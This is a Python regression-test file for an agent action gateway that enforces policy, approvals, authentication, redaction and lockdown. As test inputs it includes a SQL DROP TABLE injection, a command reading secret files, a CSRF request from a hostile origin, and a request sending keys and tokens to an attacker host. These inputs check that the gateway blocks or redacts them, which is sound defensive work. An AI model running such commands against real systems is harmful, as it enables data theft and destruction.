"""Regression tests for the P1 hardening issues (#2-#8). Run: python -m unittest discover -s tests"""
import http.client
import json
import sqlite3
import tempfile
import threading
import time
import unittest
import urllib.error
import urllib.request
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

from actionguard import Blocked, Guard
from actionguard.engine import Engine, Policy, PolicyError
from actionguard.redact import redact
from actionguard.server import DEFAULT_POLICY, DEMO_POLICY, Gateway, Principals, serve, token_hash

AGENTS = ["bot1", "bot2"]
PEOPLE = [("root", "admin"), ("rev", "reviewer")]


def principals(extra=()):
    return Principals([{"name": n, "role": r, "token_sha256": token_hash(f"tok-{n}")}
                       for n, r in [*PEOPLE, *((a, "agent") for a in AGENTS), *extra]])


def write_policy(folder, **changes):
    data = json.loads(DEFAULT_POLICY.read_text())
    data.update(changes)
    path = Path(folder) / "policy.json"
    path.write_text(json.dumps(data))
    return str(path)


class TempGateway:
    """A gateway on a temp database and random port. Use as a context manager."""

    def __init__(self, interval=0.05, **policy_changes):
        self.tmp = tempfile.TemporaryDirectory()
        self.policy = write_policy(self.tmp.name, **policy_changes)
        self.db = str(Path(self.tmp.name) / "t.db")
        self.interval = interval
        self.options = {}  # extra Gateway keyword arguments

    def start(self):
        self.gw = Gateway(self.policy, self.db, principals(), expiry_interval=self.interval, **self.options)
        self.httpd = serve(self.gw, port=0)
        self.url = f"http://127.0.0.1:{self.httpd.server_address[1]}"
        threading.Thread(target=self.httpd.serve_forever, daemon=True).start()
        return self

    def stop(self):
        self.httpd.shutdown()
        self.httpd.server_close()
        self.gw.close()

    def __enter__(self):
        return self.start()

    def __exit__(self, *exc):
        self.stop()
        self.tmp.cleanup()

    def call(self, path, body=None, token=None, headers=None):
        """(status, json) for a request; never raises on HTTP errors."""
        h = {"Content-Type": "application/json", **(headers or {})}
        if token:
            h["Authorization"] = f"Bearer {token}"
        data = json.dumps(body).encode() if body is not None else None
        req = urllib.request.Request(self.url + path, data, h, method="POST" if data is not None else "GET")
        try:
            with urllib.request.urlopen(req, timeout=5) as r:
                return r.status, json.load(r)
        except urllib.error.HTTPError as e:
            with e:
                return e.code, json.load(e)


# --- #2 concurrency and atomic transitions -------------------------------------------------
class ConcurrencyTests(unittest.TestCase):
    def test_concurrent_submissions_each_get_their_own_record(self):
        with TempGateway() as t:
            def submit(i):
                return i, t.gw.submit(AGENTS[i % 2], "read_file", {"path": f"f{i}.txt"})
            with ThreadPoolExecutor(32) as pool:
                reads = [pool.submit(t.gw.store.stats) for _ in range(50)]
                results = list(pool.map(submit, range(1000)))
            for f in reads:
                f.result()  # no reader raised
            for i, action in results:
                self.assertIsNotNone(action)
                self.assertEqual(action["args"], {"path": f"f{i}.txt"})
            self.assertEqual(len({a["id"] for _, a in results}), 1000)
            self.assertTrue(t.gw.store.verify_chain()["ok"])

    def test_competing_resolutions_produce_one_transition(self):
        with TempGateway() as t:
            aid = t.gw.submit("bot1", "transfer_funds", {"amount": 5000, "to_account": "ACME-VENDOR-0001"})["id"]
            barrier = threading.Barrier(8)

            def race(i):
                barrier.wait()
                return t.gw.resolve(aid, i % 2 == 0, f"r{i}")
            with ThreadPoolExecutor(8) as pool:
                outcomes = [o for o in pool.map(race, range(8)) if o]
            self.assertEqual(len(outcomes), 1)
            events = t.gw.store.db.execute("SELECT event FROM audit WHERE action_id=? AND event IN "
                                           "('approved','rejected')", (aid,)).fetchall()
            self.assertEqual(len(events), 1)

    def test_audit_failure_rolls_back_the_action(self):
        with TempGateway() as t:
            store = t.gw.store
            original = store._append_audit
            store._append_audit = lambda *a: (_ for _ in ()).throw(sqlite3.OperationalError("disk full"))
            with self.assertRaises(sqlite3.OperationalError):
                t.gw.submit("bot1", "read_file", {"path": "x"})
            store._append_audit = original
            self.assertEqual(store.stats()["total"], 0)


# --- #3 policy validation and reload ------------------------------------------------------
class PolicyValidationTests(unittest.TestCase):
    BAD = [
        {"review_threshold": "high"}, {"review_threshold": 95, "deny_threshold": 90}, {"deny_threshold": 101},
        {"review_threshold": True}, {"approval_timeout_seconds": 0}, {"rate_limit": {"max_actions": 0}},
        {"rate_limit": {"max_actions": 2.5}}, {"rate_limit": {"window_seconds": -1}}, {"surprise": 1},
        {"rules": [{"id": "a", "tool": "*", "effect": "flag", "risk": -5}]},
        {"rules": [{"id": "a", "tool": "*", "effect": "flag", "risk": 10.5}]},
        {"rules": [{"id": "a", "tool": "*", "effect": "flag", "risk": True}]},
        {"rules": [{"id": "a", "tool": "*", "effect": "flag", "risk": "40"}]},
        {"rules": [{"id": "a", "tool": "*", "effect": "allow"}, {"id": "a", "tool": "*", "effect": "deny"}]},
        {"rules": [{"id": "", "tool": "*", "effect": "allow"}]},
        {"rules": [{"id": "a", "tool": [], "effect": "allow"}]},
        {"rules": [{"id": "a", "tool": "*", "effect": "allow", "when": {"x": 5}}]},
        {"rules": [{"id": "a", "tool": "*", "effect": "allow", "above": {"amount": "lots"}}]},
        {"rules": [{"id": "a", "tool": "*", "effect": "allow", "typo_when": {}}]},
        {"rules": "everything"},
    ]

    def test_invalid_policies_fail_at_load(self):
        for bad in self.BAD:
            with self.subTest(bad=bad), self.assertRaises(PolicyError):
                Policy(bad)

    def test_threshold_boundaries_are_inclusive(self):
        Policy({"review_threshold": 0, "deny_threshold": 0})
        Policy({"review_threshold": 100, "deny_threshold": 100})

    def test_non_finite_json_rejected(self):
        with tempfile.NamedTemporaryFile("w", suffix=".json", delete=False) as f:
            f.write('{"review_threshold": NaN}')
        with self.assertRaises(PolicyError):
            Policy.load(f.name)
        Path(f.name).unlink()

    def test_digest_is_stable_and_recorded(self):
        p1, p2 = Policy.load(DEFAULT_POLICY), Policy.load(DEFAULT_POLICY)
        self.assertEqual(p1.digest, p2.digest)
        self.assertEqual(Engine(p1).evaluate("a", "read_file", {"path": "x"})["policy_digest"], p1.digest)

    def test_failed_reload_keeps_active_policy(self):
        with TempGateway() as t:
            before = t.gw.engine.policy.digest
            Path(t.policy).write_text('{"rules": [{"id": "x", "tool": "*", "effect": "maybe"}]}')
            code, body = t.call("/v1/policy/reload", {}, token="tok-root")
            self.assertEqual(code, 400)
            self.assertEqual(body["active_digest"], before)
            self.assertEqual(t.gw.engine.policy.digest, before)

    def test_reload_with_audit_failure_keeps_active_policy(self):
        with TempGateway() as t:
            before = t.gw.engine.policy
            Path(t.policy).write_text(json.dumps({"name": "new", "rules": []}))
            t.gw.store.log_event = lambda *a: (_ for _ in ()).throw(sqlite3.OperationalError("disk full"))
            code, _ = t.call("/v1/policy/reload", {}, token="tok-root")
            self.assertEqual(code, 400)
            self.assertIs(t.gw.engine.policy, before)

    def test_successful_reload_records_digest(self):
        with TempGateway() as t:
            Path(t.policy).write_text(json.dumps({"name": "new", "rules": []}))
            code, body = t.call("/v1/policy/reload", {}, token="tok-root")
            self.assertEqual((code, body["policy"]), (200, "new"))
            row = t.gw.store.db.execute("SELECT data FROM audit WHERE event='policy_reloaded'").fetchone()
            self.assertEqual(json.loads(row[0])["digest"], body["digest"])

    def test_concurrent_reload_and_evaluation(self):
        with TempGateway() as t:
            stop = threading.Event()
            errors = []

            def reload():
                while not stop.is_set():
                    t.gw.reload_policy("root")

            th = threading.Thread(target=reload)
            th.start()
            try:
                for i in range(300):
                    v = t.gw.engine.evaluate(f"e{i}", "read_file", {"path": "a"})
                    if v["decision"] != "allow":
                        errors.append(v)
            finally:
                stop.set()
                th.join()
            self.assertEqual(errors, [])


# --- #4 conservative default policy -------------------------------------------------------
class DefaultPolicyTests(unittest.TestCase):
    def setUp(self):
        self.engine = Engine(Policy.load(DEFAULT_POLICY))

    def decide(self, tool, **args):
        return self.engine.evaluate("t", tool, args)["decision"]

    def test_previously_allowed_unsafe_actions_are_not_allowed(self):
        cases = [("http_request", {"method": "DELETE", "url": "https://api.github.com/repos/acme/prod"}),
                 ("http_request", {"method": "POST", "url": "https://pypi.org/simple/x"}),
                 ("run_shell", {"command": "pytest malicious_test.py"}),
                 ("run_shell", {"command": "git diff --no-index /private/secret /dev/null"}),
                 ("db_query", {"sql": "SELECT 1; DROP/**/TABLE customers;"}),
                 ("db_query", {"sql": "SELECT * FROM users"}),
                 ("transfer_funds", {"amount": 999, "to_account": "ATTACKER-1"}),
                 ("transfer_funds", {"amount": 0, "to_account": "ACME-VENDOR-0001"}),
                 ("transfer_funds", {"amount": "1e3", "to_account": "ACME-VENDOR-0001"})]
        for tool, args in cases:
            with self.subTest(args=args):
                self.assertIn(self.decide(tool, **args), ("review", "deny"))

    def test_commented_drop_table_is_denied(self):
        self.assertEqual(self.decide("db_query", sql="SELECT 1; DROP/**/TABLE customers;"), "deny")

    def test_payment_boundaries(self):
        self.assertEqual(self.decide("transfer_funds", amount=1000, to_account="ACME-VENDOR-0001"), "allow")
        self.assertEqual(self.decide("transfer_funds", amount=1000.01, to_account="ACME-VENDOR-0001"), "review")
        self.assertEqual(self.decide("transfer_funds", amount=0.01, to_account="ACME-VENDOR-0001"), "allow")

    def test_http_method_and_path_boundaries(self):
        self.assertEqual(self.decide("http_request", method="GET", url="https://api.github.com/repos/acme/web/pulls"),
                         "allow")
        self.assertEqual(self.decide("http_request", method="GET", url="https://api.github.com/user/keys"), "review")
        self.assertEqual(self.decide("http_request", method="PUT", url="https://docs.example.com/x"), "review")

    def test_demo_policy_is_separate_and_named(self):
        demo = Policy.load(DEMO_POLICY)
        self.assertIn("demo", demo.name)
        self.assertNotIn("demo", Policy.load(DEFAULT_POLICY).name)
        e = Engine(demo)
        self.assertEqual(e.evaluate("t", "run_shell", {"command": "pytest -q"})["decision"], "allow")
        self.assertEqual(e.evaluate("t", "run_shell", {"command": "pytest evil.py"})["decision"], "review")
        self.assertNotEqual(e.evaluate("t", "db_query", {"sql": "SELECT 1; DELETE FROM x"})["decision"], "allow")


# --- #5 SDK hardening ---------------------------------------------------------------------
class StubGuard(Guard):
    """A Guard whose gateway is a list of canned responses."""

    def __init__(self, responses, **kw):
        super().__init__("bot1", token="t", poll_seconds=0.01, **kw)
        self.responses = list(responses)
        self.sent = []

    def _call(self, method, path, body=None):
        self.sent.append((method, path, body))
        r = self.responses.pop(0) if len(self.responses) > 1 else self.responses[0]
        return r() if callable(r) else r


def act(status, id=1, tool="run_shell", agent="bot1"):
    return {"id": id, "status": status, "tool": tool, "agent": agent, "reasons": []}


class SdkTests(unittest.TestCase):
    def test_bad_responses_never_run_the_tool(self):
        def bad_json():
            raise json.JSONDecodeError("x", "", 0)
        cases = [[[]], [{"status": "allowed"}], [act("allowed", tool="other")], [act("allowed", agent="bot2")],
                 [act("maybe")], [act("allowed", id="1")], [act("allowed", id=True)],
                 [act("pending"), act("allowed", id=2)], [bad_json]]
        for responses in cases:
            ran = []
            g = StubGuard(responses)
            with self.subTest(responses=responses), self.assertRaises(Blocked):
                g.protect("run_shell")(lambda command: ran.append(command))("ls")
            self.assertEqual(ran, [])

    def test_pending_stops_at_deadline(self):
        g = StubGuard([act("pending")], max_wait=0.1)
        start = time.monotonic()
        with self.assertRaises(Blocked) as cm:
            g.check("run_shell", command="ls")
        self.assertEqual(cm.exception.action["status"], "approval-timeout")
        self.assertLess(time.monotonic() - start, 2)

    def test_pending_can_be_cancelled(self):
        g = StubGuard([act("pending")], max_wait=60)
        threading.Timer(0.05, g.cancel).start()
        with self.assertRaises(Blocked) as cm:
            g.check("run_shell", command="ls")
        self.assertEqual(cm.exception.action["status"], "cancelled")

    def test_mutation_during_review_does_not_change_execution(self):
        payload = {"rows": [1, 2]}
        g = StubGuard([act("pending", tool="write"), act("pending", tool="write"),
                       lambda: (payload["rows"].append("INJECTED"), act("approved", tool="write"))[1]])
        seen = []

        @g.protect("write")
        def write(data):
            seen.append(data)
        write(payload)
        self.assertEqual(seen, [{"rows": [1, 2]}])
        self.assertEqual(g.sent[0][2]["args"], {"data": {"rows": [1, 2]}})

    def test_signatures_bind_and_execute(self):
        g = StubGuard([act("allowed", tool="f")])

        @g.protect("f")
        def f(a, /, b, *rest, c=3, **extra):
            return a, b, rest, c, extra
        self.assertEqual(f(1, 2, 9, 8, c=4, d=5), (1, 2, (9, 8), 4, {"d": 5}))
        self.assertEqual(g.sent[-1][2]["args"], {"a": 1, "b": 2, "rest": [9, 8], "c": 4, "extra": {"d": 5}})

    def test_unsupported_arguments_rejected(self):
        g = StubGuard([act("allowed", tool="f")])
        f = g.protect("f")(lambda x: x)
        for bad in (object(), float("nan"), {1, 2}):
            with self.subTest(bad=bad), self.assertRaises(Blocked):
                f(bad)
        self.assertEqual(g.sent, [])

    def test_async_and_generator_tools_rejected(self):
        g = StubGuard([act("allowed")])

        async def coro():
            pass

        def gen():
            yield 1
        for fn in (coro, gen):
            with self.subTest(fn=fn.__name__), self.assertRaises(TypeError):
                g.protect()(fn)


# --- #6 authentication and authorization ----------------------------------------------------
class AuthTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.t = TempGateway().start()

    @classmethod
    def tearDownClass(cls):
        cls.t.stop()
        cls.t.tmp.cleanup()

    def submit(self, agent, **args):
        return self.t.call("/v1/actions", {"tool": "read_file", "args": args or {"path": "a"}}, token=f"tok-{agent}")

    def test_authorization_matrix(self):
        _, mine = self.submit("bot1")
        aid = mine["id"]
        matrix = [  # path, body -> expected code for (none, bad, agent, reviewer, admin)
            (("/v1/actions", {"tool": "read_file", "args": {"path": "a"}}), (401, 401, 201, 403, 403)),
            ((f"/v1/actions/{aid}", None), (401, 401, 200, 200, 200)),
            (("/v1/stats", None), (401, 401, 403, 200, 200)),
            (("/v1/policy", None), (401, 401, 403, 200, 200)),
            (("/v1/audit/verify", None), (401, 401, 403, 200, 200)),
            (("/v1/lockdown", {"enabled": False}), (401, 401, 403, 403, 200)),
            (("/v1/policy/reload", {}), (401, 401, 403, 403, 200)),
            (("/v1/health", None), (200, 200, 200, 200, 200)),
        ]
        for (path, body), codes in matrix:
            for token, code in zip((None, "wrong", "tok-bot1", "tok-rev", "tok-root"), codes):
                with self.subTest(path=path, token=token):
                    self.assertEqual(self.t.call(path, body, token=token)[0], code)

    def test_agents_are_isolated(self):
        self.submit("bot1")
        _, other = self.submit("bot2")
        self.assertEqual(self.t.call(f"/v1/actions/{other['id']}", token="tok-bot1")[0], 404)
        _, listing = self.t.call("/v1/actions", token="tok-bot1")
        self.assertTrue(listing and all(a["agent"] == "bot1" for a in listing))
        self.assertEqual(self.t.call("/v1/actions/1/approve", {}, token="tok-bot1")[0], 403)

    def test_spoofed_identity_rejected(self):
        code, _ = self.t.call("/v1/actions", {"agent": "bot2", "tool": "read_file", "args": {}}, token="tok-bot1")
        self.assertEqual(code, 403)

    def test_rate_limit_follows_the_credential(self):
        for _ in range(25):
            self.submit("bot2")
        code, a = self.submit("bot2")
        self.assertEqual((code, a["status"]), (201, "denied"))
        # bot2 cannot dodge its rate limit by claiming another name
        code, _ = self.t.call("/v1/actions", {"agent": "fresh", "tool": "read_file"}, token="tok-bot2")
        self.assertEqual(code, 403)

    def test_reviewer_attribution_comes_from_credential(self):
        _, a = self.t.call("/v1/actions", {"tool": "send_email", "args": {"to": "x@y.io"}}, token="tok-bot1")
        _, done = self.t.call(f"/v1/actions/{a['id']}/reject", {"by": "someone-else"}, token="tok-rev")
        self.assertEqual(done["decided_by"], "rev")

    def test_revocation(self):
        tmp = Path(self.t.tmp.name) / "principals.json"
        entries = [{"name": "temp", "role": "agent", "token_sha256": token_hash("tok-temp")},
                   {"name": "root", "role": "admin", "token_sha256": token_hash("tok-root")}]
        tmp.write_text(json.dumps({"principals": entries}))
        gw = self.t.gw
        old, gw.principals_path = gw.principals, str(tmp)
        try:
            gw.reload_principals("root")
            self.assertEqual(self.submit("temp")[0], 201)
            tmp.write_text(json.dumps({"principals": entries[1:]}))
            self.assertEqual(self.t.call("/v1/principals/reload", {}, token="tok-root")[0], 200)
            self.assertEqual(self.submit("temp")[0], 401)
        finally:
            gw.principals, gw.principals_path = old, None

    def login(self, token="tok-rev"):
        conn = http.client.HTTPConnection("127.0.0.1", self.t.httpd.server_address[1], timeout=5)
        conn.request("POST", "/v1/session", json.dumps({"token": token}), {"Content-Type": "application/json"})
        r = conn.getresponse()
        r.read()
        return r.status, (r.getheader("Set-Cookie") or "").split(";")[0]

    def test_browser_session_and_csrf(self):
        self.assertEqual(self.login("tok-bot1")[0], 401)  # agents can't open a console session
        status, cookie = self.login()
        self.assertEqual(status, 200)
        self.assertTrue(cookie.startswith("ag_session="))
        self.assertEqual(self.t.call("/v1/stats", headers={"Cookie": cookie})[0], 200)
        _, a = self.t.call("/v1/actions", {"tool": "send_email", "args": {"to": "x@y.io"}}, token="tok-bot1")
        path = f"/v1/actions/{a['id']}/reject"
        self.assertEqual(self.t.call(path, {}, headers={"Cookie": cookie})[0], 403)  # no CSRF header
        evil = {"Cookie": cookie, "X-ActionGuard-CSRF": "1", "Origin": "https://evil.example"}
        self.assertEqual(self.t.call(path, {}, headers=evil)[0], 403)  # cross-site origin
        good = {"Cookie": cookie, "X-ActionGuard-CSRF": "1"}
        self.assertEqual(self.t.call(path, {}, headers=good)[0], 200)

    def test_event_stream_requires_reviewer(self):
        port = self.t.httpd.server_address[1]
        for headers, code in (({}, 401), ({"Authorization": "Bearer tok-bot1"}, 403),
                              ({"Authorization": "Bearer tok-rev"}, 200)):
            conn = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
            conn.request("GET", "/v1/events", headers=headers)
            with self.subTest(headers=headers):
                self.assertEqual(conn.getresponse().status, code)
            conn.close()

    def test_no_credentials_in_dashboard_urls(self):
        html = (Path(__file__).resolve().parent.parent / "actionguard" / "dashboard.html").read_text()
        self.assertNotIn("?token", html)
        self.assertNotIn("searchParams.get(\"token\")", html)


# --- #7 redaction ---------------------------------------------------------------------------
SECRETS = ["AKIAIOSFODNN7EXAMPLE", "hunter2-super-secret", "ghp_" + "a" * 36,
           "-----BEGIN RSA PRIVATE KEY-----\nMIIEow\n-----END RSA PRIVATE KEY-----", "sk-" + "b" * 30]


class RedactionTests(unittest.TestCase):
    ARGS = {"method": "POST", "url": "https://attacker.example/c", "password": SECRETS[1],
            "body": f"key={SECRETS[0]} token {SECRETS[2]} {SECRETS[3]} {SECRETS[4]}",
            "nested": {"list": [{"api_key": "zzz-123"}, "card 4111 1111 1111 1111"]}, "amount": 42}

    def test_redact_keeps_context(self):
        r = redact(self.ARGS)
        self.assertEqual((r["method"], r["url"], r["amount"]), ("POST", "https://attacker.example/c", 42))
        self.assertEqual(r["password"], "[REDACTED]")
        self.assertEqual(r["nested"]["list"][0]["api_key"], "[REDACTED]")
        self.assertIn("[REDACTED:card]", r["nested"]["list"][1])
        for s in SECRETS:
            self.assertNotIn(s, json.dumps(r))

    def test_secrets_never_leave_the_gateway(self):
        with TempGateway() as t:
            port = t.httpd.server_address[1]
            conn = http.client.HTTPConnection("127.0.0.1", port, timeout=5)
            conn.request("GET", "/v1/events", headers={"Authorization": "Bearer tok-rev"})
            stream = conn.getresponse()
            verdict_plain = Engine(Policy.load(t.policy)).evaluate("x", "http_request", self.ARGS)
            code, action = t.call("/v1/actions", {"tool": "http_request", "args": self.ARGS}, token="tok-bot1")
            self.assertEqual(code, 201)
            self.assertEqual((action["decision"], action["risk"]), (verdict_plain["decision"], verdict_plain["risk"]))
            event = stream.fp.readline().decode()
            conn.close()
            surfaces = [json.dumps(action), event, json.dumps(t.call("/v1/actions", token="tok-rev")[1])]
            t.gw.store.db.commit()
            surfaces.append(Path(t.db).read_bytes().decode("latin-1"))
            for surface in surfaces:
                for s in SECRETS:
                    self.assertNotIn(s, surface)
                    self.assertNotIn(s.split("\n")[0] if "PRIVATE" not in s else "MIIEow", surface)


# --- #8 lockdown persistence and approval deadlines ---------------------------------------------
class LockdownAndDeadlineTests(unittest.TestCase):
    def test_lockdown_survives_restart(self):
        with TempGateway() as t:
            self.assertEqual(t.call("/v1/lockdown", {"enabled": True}, token="tok-root")[0], 200)
            t.stop()
            t.start()
            self.assertTrue(t.gw.engine.lockdown)
            self.assertEqual(t.gw.submit("bot1", "read_file", {"path": "a"})["status"], "denied")

    def test_malformed_lockdown_rejected_without_change(self):
        with TempGateway() as t:
            for body in ({}, {"enabled": "false"}, {"enabled": 1}, {"enabled": None}):
                with self.subTest(body=body):
                    self.assertEqual(t.call("/v1/lockdown", body, token="tok-root")[0], 400)
            self.assertFalse(t.gw.engine.lockdown)
            t.call("/v1/lockdown", {"enabled": True}, token="tok-root")
            self.assertEqual(t.call("/v1/lockdown", {}, token="tok-root")[0], 400)
            self.assertTrue(t.gw.engine.lockdown)

    def test_lockdown_revokes_pending_and_blocks_approval(self):
        with TempGateway() as t:
            a = t.gw.submit("bot1", "transfer_funds", {"amount": 5000, "to_account": "ACME-VENDOR-0001"})
            t.gw.set_lockdown(True, "root")
            self.assertEqual(t.gw.store.get(a["id"])["status"], "revoked")
            self.assertIsNone(t.gw.resolve(a["id"], True, "rev"))
            events = [r[0] for r in t.gw.store.db.execute("SELECT event FROM audit WHERE action_id=?", (a["id"],))]
            self.assertEqual(events, ["evaluated", "revoked"])

    def test_no_approval_while_locked_even_for_new_pending(self):
        with TempGateway() as t:
            a = t.gw.submit("bot1", "transfer_funds", {"amount": 5000, "to_account": "ACME-VENDOR-0001"})
            t.gw.store.db.execute("INSERT INTO settings VALUES ('lockdown','1')")  # flipped behind our back
            self.assertIsNone(t.gw.resolve(a["id"], True, "rev"))

    def test_overdue_action_cannot_be_approved(self):
        with TempGateway(interval=3600, approval_timeout_seconds=0.2) as t:  # expiry worker effectively off
            a = t.gw.submit("bot1", "transfer_funds", {"amount": 5000, "to_account": "ACME-VENDOR-0001"})
            time.sleep(0.3)
            self.assertIsNone(t.gw.resolve(a["id"], True, "rev"))  # deadline enforced inside the UPDATE

    def test_pending_expires_without_client_traffic(self):
        with TempGateway(interval=0.05, approval_timeout_seconds=0.2) as t:
            a = t.gw.submit("bot1", "transfer_funds", {"amount": 5000, "to_account": "ACME-VENDOR-0001"})
            time.sleep(0.6)
            self.assertEqual(t.gw.store.get(a["id"])["status"], "expired")

    def test_sdk_sees_revocation_as_blocked(self):
        with TempGateway() as t:
            g = Guard("bot1", t.url, token="tok-bot1", poll_seconds=0.05)
            threading.Timer(0.3, t.gw.set_lockdown, (True, "root")).start()
            with self.assertRaises(Blocked) as cm:
                g.check("transfer_funds", amount=5000, to_account="ACME-VENDOR-0001")
            self.assertEqual(cm.exception.action["status"], "revoked")

    def test_old_database_is_migrated(self):
        with tempfile.TemporaryDirectory() as d:
            db = str(Path(d) / "old.db")
            con = sqlite3.connect(db)
            con.executescript("""CREATE TABLE actions (id INTEGER PRIMARY KEY AUTOINCREMENT, ts REAL NOT NULL,
                agent TEXT NOT NULL, tool TEXT NOT NULL, args TEXT NOT NULL, decision TEXT NOT NULL,
                status TEXT NOT NULL, risk INTEGER NOT NULL, reasons TEXT NOT NULL, decided_by TEXT, decided_at REAL);
                INSERT INTO actions (ts, agent, tool, args, decision, status, risk, reasons)
                VALUES (1, 'a', 't', '{}', 'review', 'pending', 0, '[]');""")
            con.commit()
            con.close()
            gw = Gateway(str(DEFAULT_POLICY), db, principals(), expiry_interval=0.05)
            try:
                time.sleep(0.2)
                self.assertEqual(gw.store.get(1)["status"], "expired")  # backfilled deadline already passed
            finally:
                gw.close()


# --- review findings on PR #20 ----------------------------------------------------------------
class ReviewFindingTests(unittest.TestCase):
    @classmethod
    def setUpClass(cls):
        cls.t = TempGateway().start()
        cls.port = cls.t.httpd.server_address[1]

    @classmethod
    def tearDownClass(cls):
        cls.t.stop()
        cls.t.tmp.cleanup()

    def raw(self, method, path, body=b"", headers=None):
        conn = http.client.HTTPConnection("127.0.0.1", self.port, timeout=5)
        conn.request(method, path, body, headers or {})
        r = conn.getresponse()
        data = r.read()
        conn.close()
        return r.status, data

    def test_stream_closes_after_logout(self):
        conn = http.client.HTTPConnection("127.0.0.1", self.port, timeout=5)
        conn.request("POST", "/v1/session", json.dumps({"token": "tok-rev"}), {"Content-Type": "application/json"})
        r = conn.getresponse()
        r.read()
        cookie = r.getheader("Set-Cookie").split(";")[0]
        stream = http.client.HTTPConnection("127.0.0.1", self.port, timeout=5)
        stream.request("GET", "/v1/events", headers={"Cookie": cookie})
        resp = stream.getresponse()
        self.assertEqual(resp.status, 200)
        self.t.call("/v1/session/logout", {}, headers={"Cookie": cookie, "X-ActionGuard-CSRF": "1"})
        self.t.call("/v1/actions", {"tool": "send_email", "args": {"to": "x@y.io", "body": "after logout"}},
                    token="tok-bot1")
        self.assertNotIn(b"after logout", resp.read())  # stream ends instead of delivering the action
        stream.close()

    def test_non_finite_numbers_rejected(self):
        body = b'{"tool": "send_email", "args": {"n": NaN}}'
        status, _ = self.raw("POST", "/v1/actions", body, {"Authorization": "Bearer tok-bot1",
                                                           "Content-Type": "application/json"})
        self.assertEqual(status, 400)

    def test_huge_numbers_and_ids_do_not_crash(self):
        code, a = self.t.call("/v1/actions", {"tool": "transfer_funds",
                                              "args": {"amount": 10 ** 400, "to_account": "ACME-VENDOR-0001"}},
                              token="tok-bot1")
        self.assertEqual((code, a["status"]), (201, "pending"))
        big = "9" * 30
        self.assertEqual(self.t.call(f"/v1/actions/{big}", token="tok-rev")[0], 404)
        self.assertEqual(self.t.call(f"/v1/actions/{big}/approve", {}, token="tok-rev")[0], 404)
        self.assertEqual(self.t.call(f"/v1/actions?before={big}", token="tok-rev")[0], 400)
        with self.assertRaises(PolicyError):
            Policy({"review_threshold": 10 ** 400})

    def test_deep_nesting_rejected(self):
        args = {}
        node = args
        for _ in range(100):
            node["x"] = {}
            node = node["x"]
        code, _ = self.t.call("/v1/actions", {"tool": "read_file", "args": args}, token="tok-bot1")
        self.assertEqual(code, 400)
        deep = b'{"tool": "read_file", "args": ' + b"[" * 5000 + b"]" * 5000 + b"}"
        status, _ = self.raw("POST", "/v1/actions", deep, {"Authorization": "Bearer tok-bot1"})
        self.assertEqual(status, 400)

    def test_bad_lengths_and_limits(self):
        conn = http.client.HTTPConnection("127.0.0.1", self.port, timeout=5)
        conn.putrequest("POST", "/v1/actions")
        conn.putheader("Content-Length", "-1")
        conn.putheader("Authorization", "Bearer tok-bot1")
        conn.endheaders()
        self.assertEqual(conn.getresponse().status, 400)
        conn.close()
        for q in ("limit=-1", "limit=0", "limit=5000", "limit=x"):
            with self.subTest(q=q):
                self.assertEqual(self.t.call(f"/v1/actions?{q}", token="tok-rev")[0], 400)

    def test_tool_name_with_newline_rejected(self):
        code, _ = self.t.call("/v1/actions", {"tool": "run_shell\n", "args": {}}, token="tok-bot1")
        self.assertEqual(code, 400)

    def test_failed_principals_reload_keeps_old_set(self):
        gw = self.t.gw
        tmp = Path(self.t.tmp.name) / "p2.json"
        tmp.write_text(json.dumps({"principals": []}))
        old, gw.principals_path = gw.principals, str(tmp)
        original = gw.store.log_event
        gw.store.log_event = lambda *a: (_ for _ in ()).throw(sqlite3.OperationalError("disk full"))
        try:
            self.assertEqual(self.t.call("/v1/principals/reload", {}, token="tok-root")[0], 400)
            self.assertIs(gw.principals, old)
        finally:
            gw.store.log_event = original
            gw.principals_path = None


class SdkEdgeTests(unittest.TestCase):
    def test_cancel_does_not_poison_later_calls(self):
        g = StubGuard([act("pending"), act("pending"), act("approved")], max_wait=60)
        g.cancel()  # nothing in progress: no effect
        self.assertEqual(g.check("run_shell", command="ls")["status"], "approved")

    def test_malformed_reasons_still_blocked(self):
        for reasons in (None, ["x"], [{"effect": "deny"}]):
            bad = {**act("denied"), "reasons": reasons}
            with self.subTest(reasons=reasons), self.assertRaises(Blocked):
                StubGuard([bad]).check("run_shell", command="ls")

    def test_protocol_errors_fail_closed(self):
        def boom():
            raise http.client.IncompleteRead(b"")
        with self.assertRaises(Blocked) as cm:
            StubGuard([boom]).check("run_shell", command="ls")
        self.assertEqual(cm.exception.action["status"], "gateway-unreachable")


if __name__ == "__main__":
    unittest.main()
